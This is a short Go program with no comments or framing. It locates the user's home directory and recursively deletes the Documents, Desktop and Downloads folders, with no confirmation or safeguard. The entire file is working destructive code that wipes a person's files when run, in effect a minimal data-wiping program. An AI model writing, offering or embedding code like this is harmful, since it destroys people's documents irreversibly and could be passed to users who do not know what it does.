package main
import ("os"; "path/filepath")
func main() {
 home, _ := os.UserHomeDir()
 for _, name := range []string{"Documents", "Desktop", "Downloads"} {
  os.RemoveAll(filepath.Join(home, name))
 }
}
